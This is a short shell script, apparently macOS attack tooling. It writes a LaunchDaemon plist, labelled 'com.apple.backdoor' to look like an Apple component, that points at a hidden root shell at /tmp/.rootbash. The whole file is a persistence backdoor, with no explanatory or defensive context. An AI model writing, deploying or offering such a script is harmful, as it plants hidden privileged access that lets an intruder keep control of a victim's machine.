#!/bin/sh
cat <<EOF > /Library/LaunchDaemons/com.apple.backdoor.plist
<plist version="1.0"><dict>
<key>Label</key><string>com.apple.backdoor</string>
<key>ProgramArguments</key><array><string>/tmp/.rootbash</string></array>
</dict></plist>
EOF
